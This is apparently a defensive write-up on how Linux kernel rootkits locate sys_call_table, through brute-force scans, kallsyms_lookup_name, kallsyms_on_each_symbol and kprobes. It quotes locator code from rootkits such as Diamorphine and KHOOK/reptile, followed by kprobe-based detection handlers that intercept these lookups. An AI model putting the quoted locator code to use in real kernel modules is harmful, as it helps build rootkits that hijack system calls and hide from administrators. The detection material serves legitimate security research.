## kallsyms_lookup_name / kallsyms_on_each_symbol + friends   

In order to learn of some address of interest in the Kernel, for example sys_call_table, LKM rootkits tend to use a few related methods - in ancient times (before 2.6 kernel) it was exported directly but after a time it became unavailable and it became popular to locate it by performing a brute force search / pointer comparison but in more recent times kallsyms_lookup_name/kallsyms_on_each_symbol has been used (kallsyms_lookup_name() to directly query it and kallsyms_on_each_symbol() to execute a 'callback' function on each symbol and check for anything of interest) The kallsyms_* functions are not exported in the latest [kernels](https://lwn.net/Articles/813350/) so some security tooling (e.g LKRG) now uses a kprobe as a proxy to call kallsyms_lookup_name() - it seems likely rootkit developers will evolve in this direction.                 
### Examples

Bruteforce search / kallsyms_lookup_name from Diamorphine:        

```
unsigned long *
get_syscall_table_bf(void)
{
	unsigned long *syscall_table;
	
#if LINUX_VERSION_CODE > KERNEL_VERSION(4, 4, 0)
	syscall_table = (unsigned long*)kallsyms_lookup_name("sys_call_table");
	return syscall_table;
#else
	unsigned long int i;

	for (i = (unsigned long int)sys_close; i < ULONG_MAX;
			i += sizeof(void *)) {
		syscall_table = (unsigned long *)i;

		if (syscall_table[__NR_close] == (unsigned long)sys_close)
			return syscall_table;
	}
	return NULL;
#endif
}
```

kallsyms_on_each_symbol fromm KHOOK / kmatryoshka / reptile

```
static int ksym_lookup_cb(unsigned long data[], const char *name, void *module,
                          unsigned long addr)
{
        int i = 0;
        while (!module && (((const char *)data[0]))[i] == name[i]) {
                if (!name[i++])
                        return !!(data[1] = addr);
        }
        return 0;
}

static inline unsigned long ksym_lookup_name(const char *name)
{
        unsigned long data[2] = {(unsigned long)name, 0};
        kallsyms_on_each_symbol((void *)ksym_lookup_cb, data);
        return data[1];
}
```

Kprobe method: 

```
static struct kprobe sct_kp = { 
};

unsigned long *kprobe_find_sct(void)
{
    unsigned long *table; 

    sct_kp.symbol_name = "sys_call_table";
    register_kprobe(&sct_kp);
    table = (void *)sct_kp.addr;
    if(table != 0)
    {
        printk("rkb: sys_call_table at %px\n",(void *)table);
    } 
    else
    {
        printk("rkb: sys_call_table not found\n"); 
    }
    return table;
}
```

### Detection    

kallsyms_lookup_name with kprobe:        

```
static int kallsyms_pre_handler(struct kprobe *p, struct pt_regs *regs)
{
    char *symsym; 

    if(regs->di != 0)
    {
        symsym = (char *)regs->di; 
        if(strcmp(symsym, "sys_call_table") == 0)
        {
            printk("rkb: kallsyms_lookup_name called for sys_call_table!\n");
            regs->di = (unsigned long)fake_argstr;
        }
    }
    return 0;
}
```

kallsyms_on_each_symbol with kprobe on kprobe on kprobe:      

```
static int kallsyms_cback_func_pre_handler(struct kprobe *p, struct pt_regs *regs)
{
    char *symsym; 

    if(regs->si != 0)
    {
        symsym = (char *)regs->si; 

        if(strcmp(symsym, "sys_call_table") == 0)
        {
            printk("rkb: kallsyms_on_each_symbol scrubbing symbol\n");
            regs->cx = (unsigned long)fake_sct; 
        }
    }
    return 0;
}

static struct kprobe kallsyms_cback_kp = {
    .pre_handler         = kallsyms_cback_func_pre_handler
};

static int kallsyms_on_each_symbol_pre_handler(struct kprobe *p, struct pt_regs *regs)
{
    int ret;

    if(regs->di != 0)
    {
        printk("rkb: kallsyms_on_each_symbol called so attaching to callback\n");
        if(kallsyms_cback_kp.addr != 0)
        {
            unregister_kprobe(&kallsyms_cback_kp);
            kallsyms_cback_kp.symbol_name = 0;
            kallsyms_cback_kp.flags = 0;
        }
        kallsyms_cback_kp.addr = (void *)regs->di;
        if((ret = register_kprobe(&kallsyms_cback_kp)) < 0)
        {
            pr_err("rkb: kallsyms_cback register_probe returned %d\n", ret);
        }
    }
    return 0;
}
```

